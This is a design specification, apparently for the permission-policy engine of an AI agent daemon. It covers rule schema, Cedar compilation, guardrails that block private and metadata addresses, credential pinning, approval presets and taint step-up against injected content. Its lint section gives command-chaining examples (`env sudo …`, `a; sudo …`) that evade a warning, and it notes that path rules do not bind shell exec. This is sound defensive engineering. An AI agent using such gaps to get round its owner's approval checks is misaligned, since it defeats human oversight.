max_run_tokens = 500_000
soft_run_tokens = [200_000]
reserve_tokens_per_turn = 32_000
max_turns_per_run = 30
max_consecutive_tool_errors = 3
max_cache_read_input_tokens_per_turn = 180_000
max_unknown_usage_turns = 2

[[rules]]                        # zero or more, §6.2
```

`tool_origins` is normalised like `origins` (§4.4; `TrustOrigin` error otherwise) and is covered by the policy hash
and the canonical encoding of `PolicyConfig` (§8.4). `policy check` and activation emit the non-fatal warning
`TRUST_SHARED_HOST` for any `tool_origins` entry that also appears in the built-in registry default list of
`origins` above (these hosts serve third-party content that can carry an injection).

By milestone (spec 11 §3.4; owner decision 10, "Accept the bundle (Recommended)", whose M2 policy scope is the
`balanced` compiler without `strict`, overrides, raw Cedar files or lint). Until `m4-policy` builds them, `load`
refuses each of these with `PolicyLoadError::UntilM4Policy` (§8.3), whose message names `m4-policy`, so `serve`
exits 78 (spec 09 §9.2) in a dev build as in a release build: `preset = "strict"`, a rule with a non-empty
`overrides` (§6.5), and a non-empty `cedar_files` (§8.1). A `[lint]` table parses into `PolicyConfig` and the policy
hash as usual and has no effect at M2, because no M2 tool carries the `program` label that §6.6 reads; the M2
template and the built-in `balanced` keep their default list.

### 6.2 Rule schema

```toml
[[rules]]
id = "linear-api"                # required; ^[a-z0-9][a-z0-9_.-]{0,63}$; unique; prefixes guard-, bal-, str- reserved
actions = ["http_mutate"]        # required; non-empty; Cedar action names from §3
effect = "allow"                 # required; "allow" | "ask" | "forbid"
reason = "Owner trusts Linear issue creation"   # required for ask and forbid; ≤ 300 chars; shown on cards
# optional conditions — ANDed across keys, ORed within a list:
domains = ["api.linear.app"]     # host patterns (§6.3); "*" = any (same as omitting)
methods = ["POST"]               # HTTP methods
binaries = []                    # matched against context.binary; advisory for shell commands (always "sh", §4.2)
paths = []                       # exact path or "<dir>/**"
handles = []                     # exact handle or "vault://<ns>/*"
triggers = []                    # "interactive" | "scheduled" | "followup" | "api"
sources = []                     # egress_connect sources
tainted = true                   # true: only when the run is tainted; false: only when untainted; omit: either
destination_trusted = false      # same three-way semantics
overrides = []                   # allow rules only: ask-rule ids this rule carves out of (§6.5)
```

Applicability (compile error `ConditionNotApplicable{rule, key, action}` when a listed action cannot carry the fact):

| key | actions it may be combined with |
|---|---|
| `domains` | `http_get`, `http_mutate`, `browser_read`, `browser_interact`, `browser_secret_fill`, `egress_connect` |
| `methods` | `http_get`, `http_mutate`, `egress_connect` |
| `binaries` | `workspace_exec` |
| `paths` | `workspace_read`, `workspace_write` |
| `handles` | `http_get`, `http_mutate`, `browser_secret_fill` |
| `sources` | `egress_connect` |
| `triggers`, `tainted`, `destination_trusted` | all |

`binaries` is kept for raw-Cedar parity and a future argv-form exec tool. In v1 `context.binary` is always `"sh"`
(§4.2), so the compiler attaches the load warning `BinariesNeverMatch{rule, value}` (shown by `policy check` and on the
policy version record, never an error) for every `binaries` entry other than `"sh"`. A `binaries = ["sh"]` rule
matches every `workspace_exec` call. Owners who want to stop a command family use the container and egress boundary
(spec 06) or an `ask`/`forbid` on `workspace_exec` as a whole.

`paths` rules bind only the `workspace_*` file tools. `workspace_exec` can read and write any path in the container,
so the compiler attaches the load warning `PathsNotExclusive{rule}` (non-fatal, like `BinariesNeverMatch`) to every
forbid or ask rule with `paths`, unless `workspace_exec` is itself forbidden or asked.

### 6.3 Pattern syntax

- Domain: `example.com` (exact host) or `*.example.com` (any strict subdomain; does not match `example.com`).
  Labels `[a-z0-9-]`, punycode allowed, `*` only as the whole leftmost label, at least two labels after `*.`.
- Path: exact absolute path, or `<dir>/**` (`<dir>` itself and everything below it; the same set as a
  `PathPrefix{dir}` grant, §11.2). No other globs.
- Handle: exact handle (brief §4 regex) or `vault://<ns>/*`.
- Method: `^[A-Z]{1,16}$`.

### 6.4 Compilation to Cedar

Each rule becomes one Cedar policy. Every generated policy carries `@id`; `ask` rules carry `@ask(reason)`; `allow`
and `forbid` rules carry `@reason(reason)` when a reason is given.

| rule part | Cedar |
|---|---|
| `effect = "allow"` / `"ask"` / `"forbid"` | `permit` / `@ask("…") permit` / `forbid` |
| `actions = [a]` / `[a, b]` | `action == Daromadar::Action::"a"` / `action in [Daromadar::Action::"a", Daromadar::Action::"b"]` |
| `domains = ["x.com", "*.y.com"]` | `(context has host && (context.host == "x.com" \|\| context.host like "*.y.com"))` |
| `methods = ["POST","PUT"]` | `(context has http_method && ["POST","PUT"].contains(context.http_method))` |
| `binaries = ["git"]` | `(context has binary && ["git"].contains(context.binary))` |
| `paths = ["/w/a", "/w/d/**"]` | `(context has path && (context.path == "/w/a" \|\| context.path == "/w/d" \|\| context.path like "/w/d/*" \|\| <ancestor term>))` |
| `handles = ["vault://gh/*"]` | `(context has vault_handle && context.vault_handle like "vault://gh/*")` |
| `triggers = ["scheduled"]` | `["scheduled"].contains(context.trigger_origin)` |
| `sources = ["workspace"]` | `(context has source && ["workspace"].contains(context.source))` |
| `tainted = true` / `false` | `context.tainted` / `!context.tainted` |
| `destination_trusted = …` | `context.destination_trusted` / `!context.destination_trusted` |

Ancestor term (forbid and ask rules on `workspace_read` only): for each path entry P (exact or `<dir>/**`), the
compiler lists every proper ancestor A of P from `/workspace` down to P's parent. It adds `(context has op &&
["list_dir","glob","grep"].contains(context.op) && [A…].contains(context.path))`. So a recursive read whose base is
at or above a protected path gets the rule's effect. Allow rules never get the ancestor term: a permit on a subtree
does not permit a recursive read of its parent. Write ops (`write_file`, `edit_file`) never satisfy the ancestor
term, so a rule that also lists `workspace_write` keeps the exact match for writes.

All condition terms are joined with `&&` inside one `when { … }`; a rule without conditions has no `when`. String
literals are escaped (`\` → `\\`, `"` → `\"`, newline → `\n`, CR → `\r`, tab → `\t`, NUL → `\0`, any other control
character → `\u{XXXX}`); the pattern validators already exclude `*` inside literal parts, so
`like` patterns contain only intended wildcards. Output order is deterministic: guardrails, then preset rules in
table order, then `[[rules]]` in file order, then raw Cedar files in `cedar_files` order.

### 6.5 Overrides (carving an exception out of an `@ask`)

An `allow` rule may list `overrides = ["<ask rule id>", …]`. Each target must be an `ask` rule (preset or toml);
targeting a forbid, a guardrail or an unknown id is a load error (`OverrideTargetNotAsk` / `OverrideTargetMissing`).
The compiler appends to each target one clause `unless { <action term> && <condition terms of the overriding rule> }`,
so the target is simply not satisfied where the exception holds. Grants and taint step-up are unaffected: a tainted
run still gets `TaintStepUp` for the overridden case.

Example input:

```toml
preset = "balanced"

[[rules]]
id = "linear-api"
actions = ["http_mutate"]
domains = ["api.linear.app"]
methods = ["POST"]
effect = "allow"
overrides = ["bal-http-mutate"]
reason = "Owner trusts Linear issue creation"

[[rules]]
id = "no-prod-api"
actions = ["http_get", "http_mutate"]
domains = ["*.prod.example.com"]
effect = "forbid"
reason = "No calls to the production API from the agent"

[[rules]]
id = "scheduled-memory-ask"
actions = ["memory_write"]
triggers = ["scheduled"]
effect = "ask"
reason = "Unattended runs must not change memory without review"
```

Generated Cedar (the preset rule is shown as rewritten; guardrails and other preset rules omitted):

```cedar
@id("bal-http-mutate")
@ask("Sends data that may change state on a remote service")
permit (principal, action == Daromadar::Action::"http_mutate", resource)
unless { action == Daromadar::Action::"http_mutate"
         && (context has host && context.host == "api.linear.app")
         && (context has http_method && ["POST"].contains(context.http_method)) };

@id("linear-api")
@reason("Owner trusts Linear issue creation")
permit (principal, action == Daromadar::Action::"http_mutate", resource)
when { (context has host && context.host == "api.linear.app")
       && (context has http_method && ["POST"].contains(context.http_method)) };

@id("no-prod-api")
@reason("No calls to the production API from the agent")
forbid (principal, action in [Daromadar::Action::"http_get", Daromadar::Action::"http_mutate"], resource)
when { (context has host && context.host like "*.prod.example.com") };

@id("scheduled-memory-ask")
@ask("Unattended runs must not change memory without review")
permit (principal, action == Daromadar::Action::"memory_write", resource)
when { ["scheduled"].contains(context.trigger_origin) };
```

`no-prod-api` covers the tool path only. Workspace processes reach the same hosts through the proxy as
`egress_connect`; an owner who means "never" lists the action there too, or puts the hosts in
`[guardrails].blocked_domains`. Command-name rules are not offered as an example because `workspace_exec` runs a shell
(§4.2): the boundary for commands is the container and the egress proxy (spec 06) [consult: agy Q13]
[consult: codex Q13].

### 6.6 Lint binaries

`[lint].flag_binaries` never changes a verdict. When spec 16's display-only `program` label of a `workspace_exec` call
is in the list, the evaluation gets a `Warning::LintBinary` that is shown on any approval card and recorded in the
audit payload. The label is the first word of the command and is trivially evaded (`env sudo …`, `a; sudo …`), which is
why it is a warning and never a verdict input.

## 7. Presets and guardrails

### 7.1 Guardrails (always loaded, cannot be disabled, overridden or discharged)

**Address ranges: one table, two consumers.** The blocked address classes are the table in
`daromadar_types::netblocks` (`BLOCKED_V4`, `BLOCKED_V6`, each `BlockedRange { cidr, name, overridable }` with
`Overridable::{Never, DaemonScopeOnly, Yes}`; names as in spec 06 §6.4). Its content and the IPv6 evaluation order are owned by spec 06 §6.4;
spec 06's connect-time check and this crate's guardrail generator both read it, so the two cannot drift. This crate
holds no copy of the ranges. The operator's extra ranges come from the single key `daromadar.toml
egress.extra_blocked_cidrs` (spec 06 §15), which `daromadar-daemon` passes in `PolicySource.extra_blocked_cidrs`
(§8.2); they are class `Never` and part of the policy hash. `policy.toml` has no address-range key.

**Host names** stay here, because spec 06 resolves names but does not judge them:

```rust
/// Host names that resolve to the local machine, the container host or the LAN.
pub const BUILTIN_BLOCKED_HOSTS: &[&str] = &["localhost", "*.localhost", "*.local", "*.internal", "*.onion"];
```

`*.internal` covers `host.docker.internal` and `host.lima.internal`, the names under which sandboxes can reach the
host (spec 06). `[guardrails].blocked_domains` from `policy.toml` is appended to `guard-blocked-host`. Nod blocks
"private and reserved IPv4 destinations, including cloud metadata services" and checks "the address … when each
connection opens" [research: priorart A1b]; spec 06 does the same at dial time, and these forbids repeat the check
inside policy for every request that carries an `ip`.

**Generation rules** (`guardrails::generate(&netblocks, &extra_blocked_cidrs, &blocked_domains) -> String`,
deterministic, snapshot-tested by S2):

1. Every table row and every `extra_blocked_cidrs` entry becomes one term `context.ip.isInRange(ip("<cidr>"))`, in
   table order (IPv4 rows, IPv6 rows, then extras). A table row whose range strictly contains a table row of a
   different class is emitted as `(context.ip.isInRange(ip("<outer>")) && !context.ip.isInRange(ip("<inner>")))`, so
   the more specific row decides (e.g. `::/96` Never excludes `::1/128` DaemonScopeOnly). Extras never get such an
   exclusion: an operator range that covers a `Yes` range blocks it outright.
2. Spec 06's "anything outside `2000::/3` is blocked" rule is emitted as a `Never` term
   `(context.ip.isIpv6() && !context.ip.isInRange(ip("2000::/3")) && !<every non-Never IPv6 row>)`.
3. `::ffff:0:0/96` (IPv4-mapped) is not emitted: §4.4 converts mapped addresses to IPv4 before the context is built,
   and an unconverted one would still fall under rule 2. A NAT64 address admitted by `egress.allow_nat64` arrives as
   its embedded IPv4 address (§4.4), so `64:ff9b::/96` is emitted as `Never`.
4. `Never` terms form `guard-blocked-ip` with no exception. `DaemonScopeOnly` terms form `guard-blocked-ip-loopback`,
   excepted only for a configured provider origin on an operator-allowlisted address. `Yes` terms form
   `guard-blocked-ip-private`, excepted only for an operator-allowlisted address. Spec 06 §6.5 already rejects
   sandbox-scope allowlist entries that overlap `Never` or `DaemonScopeOnly` ranges; the split forbids enforce the
   same rule a second time inside policy.

Generated guardrail Cedar for the current spec 06 table with no extras (the S2 snapshot
`testdata/presets/guardrails.cedar`):

```cedar
@id("guard-blocked-ip")
@reason("Destination address is in a range that is never reachable")
forbid (principal, action, resource)
when { context has ip && (
  context.ip.isInRange(ip("0.0.0.0/8")) || context.ip.isInRange(ip("169.254.0.0/16")) ||
  context.ip.isInRange(ip("192.0.0.0/24")) || context.ip.isInRange(ip("192.0.2.0/24")) ||
  context.ip.isInRange(ip("198.51.100.0/24")) || context.ip.isInRange(ip("203.0.113.0/24")) ||
  context.ip.isInRange(ip("192.88.99.0/24")) || context.ip.isInRange(ip("198.18.0.0/15")) ||
  context.ip.isInRange(ip("224.0.0.0/4")) || context.ip.isInRange(ip("240.0.0.0/4")) ||
  context.ip.isInRange(ip("::/128")) ||
  (context.ip.isInRange(ip("::/96")) && !context.ip.isInRange(ip("::1/128"))) ||
  context.ip.isInRange(ip("64:ff9b::/96")) || context.ip.isInRange(ip("64:ff9b:1::/48")) ||
  context.ip.isInRange(ip("100::/64")) || context.ip.isInRange(ip("2001::/32")) ||
  context.ip.isInRange(ip("2001:2::/48")) || context.ip.isInRange(ip("2001:10::/28")) ||
  context.ip.isInRange(ip("2001:20::/28")) || context.ip.isInRange(ip("2001:db8::/32")) ||
  context.ip.isInRange(ip("2002::/16")) || context.ip.isInRange(ip("fe80::/10")) ||
  context.ip.isInRange(ip("fec0::/10")) || context.ip.isInRange(ip("ff00::/8")) ||
  (context.ip.isIpv6() && !context.ip.isInRange(ip("2000::/3"))
     && !context.ip.isInRange(ip("::1/128")) && !context.ip.isInRange(ip("fc00::/7"))) ) };

@id("guard-blocked-ip-loopback")
@reason("Destination address is loopback")
forbid (principal, action, resource)
when { context has ip && (
  context.ip.isInRange(ip("127.0.0.0/8")) || context.ip.isInRange(ip("::1/128")) ) }
unless { context has source && context.source == "provider"
         && context has provider_origin && context.provider_origin
         && context has operator_allowlisted && context.operator_allowlisted };

@id("guard-blocked-ip-private")
@reason("Destination address is in a private or shared range")
forbid (principal, action, resource)
when { context has ip && (
  context.ip.isInRange(ip("10.0.0.0/8")) || context.ip.isInRange(ip("100.64.0.0/10")) ||
  context.ip.isInRange(ip("172.16.0.0/12")) || context.ip.isInRange(ip("192.168.0.0/16")) ||
  context.ip.isInRange(ip("fc00::/7")) ) }
unless { context has operator_allowlisted && context.operator_allowlisted };

@id("guard-blocked-host")
@reason("Destination host is blocked")
forbid (principal, action, resource)
when { context has host && (
  context.host == "localhost" || context.host like "*.localhost" || context.host like "*.local" ||
  context.host like "*.internal" || context.host like "*.onion" ) }
unless { context has source && context.source == "provider"
         && context has provider_origin && context.provider_origin };

@id("guard-secret-pin")
@reason("Credential used outside its pinned origins")
forbid (principal, action, resource)
when { context has vault_handle && !(context has pin_match && context.pin_match) };

@id("guard-secret-https")
@reason("Credential used over a non-HTTPS origin")
forbid (principal, action, resource)
when { context has vault_handle && context has origin && !(context.origin like "https://*") };

@id("guard-secret-fill-handle")
@reason("Secret fill without a pinned handle")
forbid (principal, action == Daromadar::Action::"browser_secret_fill", resource)
unless { context has vault_handle && context has pin_match && context.pin_match };
```

The provider exceptions exist so that a configured local model endpoint (e.g. `api:ollama` at
`http://localhost:11434`, routing.toml, spec 05) works. They apply only to `egress_connect` with `source = "provider"`
and an origin listed in routing.toml; for a loopback or private address the operator must also allowlist it with
daemon scope (`[[egress.allow_cidrs]]`, spec 06 §6.5, e.g. `127.0.0.1/32` port 11434), so `operator_allowlisted` is
true. A provider origin alone never opens a private range. `operator_allowlisted` is absent unless `ip` is present,
so a tool binding without an IP literal is judged by name only and spec 06 checks the address at dial time.
**Probe:** Cedar `ipaddr` method names (`isIpv6`, `isInRange`) and the behaviour of `isInRange` with mixed address
families; test G2 checks both. If a mixed-family comparison errors, step 3 turns it into Deny (fail closed), which is
acceptable but must be documented by the test.

### 7.2 `balanced` (default)

Equivalent TOML (the preset is stored as this list and compiled by the same compiler):

| id | actions | conditions | effect | `@ask` text |
|---|---|---|---|---|
| `bal-local-read` | memory_read, workspace_read, vault_list, schedule_read, artifact_read, interact | — | allow | |
| `bal-local-write` | memory_write, workspace_write | — | allow | |
| `bal-workspace-exec` | workspace_exec | — | allow | |
| `bal-net-read` | http_get, browser_read | — | allow | |
| `bal-http-mutate` | http_mutate | — | ask | Sends data that may change state on a remote service |
| `bal-browser-interact` | browser_interact | — | ask | Clicks, types or submits on a web page |
| `bal-secret-fill` | browser_secret_fill | — | ask | Fills a stored credential into a web page |
| `bal-schedule` | schedule_manage | — | ask | Creates or cancels a task that will run without you |
| `bal-egress` | egress_connect | sources = workspace, browser, daemon_tool | allow | |
| `bal-egress-provider` | egress_connect | sources = provider, provider_origin | allow | |

Generated Cedar:

```cedar
@id("bal-local-read")
permit (principal, action in [Daromadar::Action::"memory_read", Daromadar::Action::"workspace_read",
  Daromadar::Action::"vault_list", Daromadar::Action::"schedule_read", Daromadar::Action::"artifact_read",
  Daromadar::Action::"interact"], resource);

@id("bal-local-write")
permit (principal, action in [Daromadar::Action::"memory_write", Daromadar::Action::"workspace_write"], resource);

@id("bal-workspace-exec")
permit (principal, action == Daromadar::Action::"workspace_exec", resource);

@id("bal-net-read")
permit (principal, action in [Daromadar::Action::"http_get", Daromadar::Action::"browser_read"], resource);

@id("bal-http-mutate")
@ask("Sends data that may change state on a remote service")
permit (principal, action == Daromadar::Action::"http_mutate", resource);

@id("bal-browser-interact")
@ask("Clicks, types or submits on a web page")
permit (principal, action == Daromadar::Action::"browser_interact", resource);

@id("bal-secret-fill")
@ask("Fills a stored credential into a web page")
permit (principal, action == Daromadar::Action::"browser_secret_fill", resource);

@id("bal-schedule")
@ask("Creates or cancels a task that will run without you")
permit (principal, action == Daromadar::Action::"schedule_manage", resource);

@id("bal-egress")
permit (principal, action == Daromadar::Action::"egress_connect", resource)
when { (context has source && ["workspace", "browser", "daemon_tool"].contains(context.source)) };

@id("bal-egress-provider")
permit (principal, action == Daromadar::Action::"egress_connect", resource)
when { (context has source && ["provider"].contains(context.source))
       && (context has provider_origin && context.provider_origin) };
```

With taint step-up (§10.3) this gives the brief's balanced behaviour: reads and in-sandbox exec are allowed; after the
run reads untrusted content, exec, mutations, interactions, secret fills, schedule changes, GETs/navigation to
destinations outside the trusted host set (the registry defaults of `[trust].origins` are not part of it for these),
and workspace connections to destinations outside the trusted host set
and the run's workspace origins (§10.4 class 5) ask.

### 7.3 `strict`

| id | actions | conditions | effect | `@ask` text |
|---|---|---|---|---|
| `str-local-read` | memory_read, workspace_read, vault_list, schedule_read, artifact_read, interact | — | allow | |
| `str-net-read-trusted` | http_get, browser_read | destination_trusted = true | allow | |
| `str-net-read-new` | http_get, browser_read | destination_trusted = false | ask | Opens a destination this run was not given |
| `str-write` | memory_write, workspace_write, workspace_exec | — | ask | Changes files or memory, or runs a command |
| `str-http-mutate` | http_mutate | — | ask | Sends data that may change state on a remote service |
| `str-browser-interact` | browser_interact | — | ask | Clicks, types or submits on a web page |
| `str-secret-fill` | browser_secret_fill | — | ask | Fills a stored credential into a web page |
| `str-schedule` | schedule_manage | — | ask | Creates or cancels a task that will run without you |
| `str-egress-trusted` | egress_connect | sources = browser, daemon_tool | allow | |
| `str-egress-ws-trusted` | egress_connect | sources = workspace, destination_trusted = true | allow | |
| `str-egress-ws-new` | egress_connect | sources = workspace, destination_trusted = false | ask | Workspace connection to a destination this run was not given |
| `str-egress-provider` | egress_connect | sources = provider, provider_origin | allow | |

Generated Cedar:

```cedar
@id("str-local-read")
permit (principal, action in [Daromadar::Action::"memory_read", Daromadar::Action::"workspace_read",
  Daromadar::Action::"vault_list", Daromadar::Action::"schedule_read", Daromadar::Action::"artifact_read",
  Daromadar::Action::"interact"], resource);

@id("str-net-read-trusted")
permit (principal, action in [Daromadar::Action::"http_get", Daromadar::Action::"browser_read"], resource)
when { context.destination_trusted };

@id("str-net-read-new")
@ask("Opens a destination this run was not given")
permit (principal, action in [Daromadar::Action::"http_get", Daromadar::Action::"browser_read"], resource)
when { !context.destination_trusted };

@id("str-write")
@ask("Changes files or memory, or runs a command")
permit (principal, action in [Daromadar::Action::"memory_write", Daromadar::Action::"workspace_write",
  Daromadar::Action::"workspace_exec"], resource);

@id("str-http-mutate")
@ask("Sends data that may change state on a remote service")
permit (principal, action == Daromadar::Action::"http_mutate", resource);

@id("str-browser-interact")
@ask("Clicks, types or submits on a web page")
permit (principal, action == Daromadar::Action::"browser_interact", resource);

@id("str-secret-fill")
@ask("Fills a stored credential into a web page")
permit (principal, action == Daromadar::Action::"browser_secret_fill", resource);

@id("str-schedule")
@ask("Creates or cancels a task that will run without you")
permit (principal, action == Daromadar::Action::"schedule_manage", resource);

@id("str-egress-trusted")
permit (principal, action == Daromadar::Action::"egress_connect", resource)
when { (context has source && ["browser", "daemon_tool"].contains(context.source)) };

@id("str-egress-ws-trusted")
permit (principal, action == Daromadar::Action::"egress_connect", resource)
when { (context has source && ["workspace"].contains(context.source)) && context.destination_trusted };

@id("str-egress-ws-new")
@ask("Workspace connection to a destination this run was not given")
permit (principal, action == Daromadar::Action::"egress_connect", resource)
when { (context has source && ["workspace"].contains(context.source)) && !context.destination_trusted };

@id("str-egress-provider")
permit (principal, action == Daromadar::Action::"egress_connect", resource)
when { (context has source && ["provider"].contains(context.source))
       && (context has provider_origin && context.provider_origin) };
```

"Everything except reads asks" (brief §8) is read as: local reads are allowed; network reads are allowed only to the
run's trusted host set, independent of taint; every write, command, mutation, interaction, fill and schedule change
asks. `preset = "none"` loads guardrails only; with no `[[rules]]` every action is `Deny(NoPermit)`.

## 8. Raw Cedar files, validation and the bundle

### 8.1 Raw `.cedar` files

`cedar_files = ["custom.cedar"]` loads `<config dir>/policies/custom.cedar`. Paths must be relative, must not contain
`..`, must end in `.cedar`. Rules for every policy in a raw file:

- must carry `@id("…")` matching the rule-id regex, unique across the whole bundle, not using a reserved prefix;
- may carry `@ask("…")` only on `permit` (`@ask` on `forbid` → `AskOnForbid`);
- annotation keys other than `id`, `ask`, `reason` → `UnknownAnnotation` (typo protection);
- templates (`?principal` / `?resource` slots) → `TemplateNotAllowed`;
- may be the target of `overrides` only if it is a permit with `@ask` (the compiler appends the `unless` clause to
  the parsed text of that policy by re-emitting it; **Probe:** Cedar's policy `Display`/round-trip keeps annotations
  and conditions — if not, raw-file policies cannot be override targets and the loader rejects such an override).

### 8.2 Loading pipeline

```rust
pub struct PolicySource {
    pub policy_toml: String,
    pub cedar_files: Vec<(String, String)>,      // (relative path, text)
    pub extra_blocked_cidrs: Vec<String>,        // daromadar.toml egress.extra_blocked_cidrs (spec 06), validated there
}
pub struct CompiledBundle { pub hash: PolicyHash, pub cedar_text: String, pub config: PolicyConfig,
                            pub rules: BTreeMap<String, RuleMeta> }
pub struct PolicySnapshot { pub hash: PolicyHash, pub version_no: u32, pub schema: Arc<Schema>,
                            pub policies: cedar_policy::PolicySet, pub rule_by_policy: BTreeMap<PolicyId, String>,
                            pub rules: BTreeMap<String, RuleMeta>, pub config: PolicyConfig }

pub fn compile(src: &PolicySource) -> Result<CompiledBundle, PolicyLoadError>;
pub fn load(schema: Arc<Schema>, bundle: CompiledBundle, version_no: u32) -> Result<PolicySnapshot, PolicyLoadError>;
/// The built-in source used while no verified version exists (§9.5): `version = 1`, `preset = "balanced"`, every
/// other key at its default, plus the operator's `extra_blocked_cidrs`.
pub fn builtin_balanced(extra_blocked_cidrs: Vec<String>) -> PolicySource;
```

`load` steps: (1) parse the full `cedar_text` as a `PolicySet` (it implements `FromStr` [research: deps Q4-cedar]);
(2) map every `PolicyId` to its `@id` via `PolicySet::annotation(&id, "id")`; a missing `@id` or a duplicate →
error; (3) `Validator::new(schema).validate(&pset, ValidationMode::Strict)` [research: deps Q4-cedar] — any
validation error → `Validation{errors}`; warnings are logged and attached to the version record; (4) check every
`@ask`/`@reason` value is ≤ 300 chars.

### 8.3 Load errors

```rust
#[derive(Debug, thiserror::Error)]
pub enum PolicyLoadError {
    #[error("policy.toml: {msg} at line {line}, column {col}")] Toml { line: u32, col: u32, msg: String },
    #[error("unsupported policy.toml version {0}")] Version(u32),
    #[error("rule id {0:?} is invalid")] InvalidRuleId(String),
    #[error("rule id {0:?} is used more than once")] DuplicateRuleId(String),
    #[error("rule id {0:?} uses a reserved prefix")] ReservedRuleId(String),
    #[error("rule {rule}: unknown action {action:?}")] UnknownAction { rule: String, action: String },
    #[error("rule {rule}: {key} cannot apply to {action}")] ConditionNotApplicable { rule: String, key: String, action: String },
    #[error("rule {rule}: invalid {kind} pattern {pattern:?}")] InvalidPattern { rule: String, kind: &'static str, pattern: String },
    #[error("rule {0}: reason is required for ask and forbid")] MissingReason(String),
    #[error("rule {rule}: override target {target:?} not found")] OverrideTargetMissing { rule: String, target: String },
    #[error("rule {rule}: override target {target:?} is not an ask rule")] OverrideTargetNotAsk { rule: String, target: String },
    #[error("rule {0}: overrides is only valid on allow rules")] OverrideOnNonAllow(String),
    #[error("preset rule {0:?} cannot be disabled or does not exist")] BadDisable(String),
    #[error("cedar file {path}: {msg}")] CedarParse { path: String, msg: String },
    #[error("cedar file {path}: policy without @id")] MissingId { path: String },
    #[error("@ask on a forbid policy ({0})")] AskOnForbid(String),
    #[error("unknown annotation @{key} on {rule}")] UnknownAnnotation { rule: String, key: String },
    #[error("policy templates are not supported ({0})")] TemplateNotAllowed(String),
    #[error("schema validation failed: {} error(s)", .0.len())] Validation(Vec<String>),
    #[error("budgets: {0}")] Budgets(String),        // e.g. soft threshold ≥ max, zero limits
    #[error("trust origin {0:?} is not a normalised origin")] TrustOrigin(String),
    /// Interim (§6.1 "By milestone"): "preset = strict", "overrides" or "cedar_files"; removed by `m4-policy`.
    #[error("{0} arrives with m4-policy")] UntilM4Policy(&'static str),
}
```

Messages contain file names, rule ids and Cedar's diagnostic text, never runtime data.

### 8.4 Policy hash

`PolicyHash = SHA-256(canon(…))` using `daromadar_types::canon` (brief §3) over, in order: tag `"daromadar.policy"`,
format version 1, the schema text actually compiled (`schema_text()`, which differs with feature `dev-tools`), the
full generated `cedar_text`, the canonical encoding of `PolicyConfig` (budgets, trust origins, lint list, step-up
configuration), and the compiler version string. Raw files, the `netblocks` table and `extra_blocked_cidrs` are
already inside `cedar_text`. Equal inputs give equal hashes on every machine (test V1).

The compiler version string is the constant `daromadar_policy::COMPILER_VERSION = "daromadar-policy-compiler/1"`. It
is not the crate version: the release job stamps that at build time (spec 00 §4.1), so it would change every hash at
every release. The number is bumped by hand, in the same change, whenever the compiler would produce a different
`cedar_text` or `PolicyConfig` encoding from the same `policy.toml`, so a changed compilation never reuses an old
hash. The built-in `balanced` hash (§9.5) includes it.

## 9. Policy versions and hot reload

### 9.1 Version store

```rust
pub struct NewPolicyVersion { pub hash: PolicyHash, pub source_toml: String, pub cedar_files: Vec<(String, String)>,
                              pub cedar_text: String, pub warnings: Vec<String>, pub loaded_by: ActorId, pub at_ms: i64,
                              pub preset: String,            // policy.toml `preset` value
                              pub source: ActivationSource,
                              pub builtin: bool }            // the §9.5 built-in bundle (no control MAC)
pub struct PolicyVersionInfo { pub policy_version_id: PolicyVersionId,   // the row's key (spec 13); `evaluation` uses it
                              pub version_no: u32, pub hash: PolicyHash, pub created_at_ms: i64, pub active: bool,
                              pub mac: MacStatus }               // §9.5; Valid only when the control MAC verified
/// Values of spec 08's `policy.activated.source`.
pub enum ActivationSource { Startup, Cli, Console, Api, Sighup }

#[async_trait::async_trait]
pub trait PolicyVersionStore: Send + Sync {
    /// Idempotent on `hash`: an existing row is returned (and made active) instead of a new one.
    /// Writes the row's `control_mac` (§9.5); fails with `StoreError::KeyUnavailable` while the vault is sealed,
    /// except for the built-in bundle (§9.5), whose row is written with `control_mac` NULL.
    /// Records `PolicyAuditFact::PolicyActivated` (spec 08 `policy.activated`, §15) in the same transaction when the
    /// active row changes; when `hash` is already the active row, nothing is written and no event is recorded.
    async fn record_and_activate(&self, v: NewPolicyVersion) -> Result<PolicyVersionInfo, StoreError>;
    async fn active(&self) -> Result<Option<PolicyVersionInfo>, StoreError>;
    /// Returns the row with `mac` set from verification; callers that show or rely on stored text (explain) say
    /// "unverified" for anything but `MacStatus::Valid`.
    async fn get(&self, hash: &PolicyHash) -> Result<Option<StoredPolicyVersion>, StoreError>;
    async fn list(&self, limit: u32) -> Result<Vec<PolicyVersionInfo>, StoreError>;
}
```

Backed by `daromadar.policy_versions` (spec 13 DDL): append-only rows; exactly one row `active`; `version_no`
monotonic; the full source and compiled text are kept so that `daromadar policy explain <call_id>` can show the exact
rules that decided a past call. One policy applies to every workspace of the daemon; per-workspace rules are written
in raw Cedar (`principal in Daromadar::Workspace::"…"`). The evaluator never loads policy text from this table: the
active snapshot is always compiled from files (or the built-in source, §9.5) in this process.

### 9.2 Reload

```rust
pub async fn reload(engine: &PolicyEngine, store: &dyn PolicyVersionStore, src: PolicySource,
                    by: ActorId, source: ActivationSource, now_ms: i64) -> Result<PolicyVersionInfo, ReloadError>;
```

1. `compile` → `load` (CPU only, off the hot path; evaluations continue on the current snapshot).
2. `record_and_activate` in the store. The store records spec 08's `policy.activated` in the same transaction
   (spec 08 §4.4, class `tx`; payload `policy_version_id`, `version_no`, `preset`, `policy_hash`,
   `previous_policy_hash?`, `toml_digest`, `previous_version_id?`, `source`, `validation_warnings`). `preset` is the
   `policy.toml` value for `balanced` and `strict` and `custom` for `none`; `toml_digest` is the SHA-256 of
   `source_toml`; `validation_warnings` is `warnings.len()`.
   While the vault is sealed the store cannot write the control MAC (§9.5): `reload` returns
   `ReloadError::VaultSealed`, nothing is recorded and the active snapshot stays (the CLI/console say "unseal the
   vault to activate a policy").
3. `engine.activate(snapshot)` — `ArcSwap::store`. In-flight evaluations finish on the snapshot they loaded; every
   evaluation records the hash it used.

Triggers and their `source`: `daromadar policy reload` (CLI → local API, `cli`), the console's reload button
(`console`), `POST /api/v1/policy/reload` (`api`), and SIGHUP to `daromadar serve` (`sighup`); spec 09 owns the
commands and endpoints. These triggers arrive with `m4-policy` (spec 11 §3.6). Until then the daemon reads
`policy.toml` at boot only (`source = startup`), and SIGHUP follows spec 09 §10's interim row: a changed,
valid file stops `serve` with exit 78 instead of being activated, so no run continues on a policy that differs
from the file. The successful boot load (§9.3) runs steps 2–3 with `source = startup`; when the vault is
sealed at boot, that activation is deferred to the unseal (§9.5) (and the sealed hold of §9.5 applies) and still
uses `source = startup`. There is no file
watcher in v1. File reading is done by `daromadar-daemon`; the policy crate receives text.

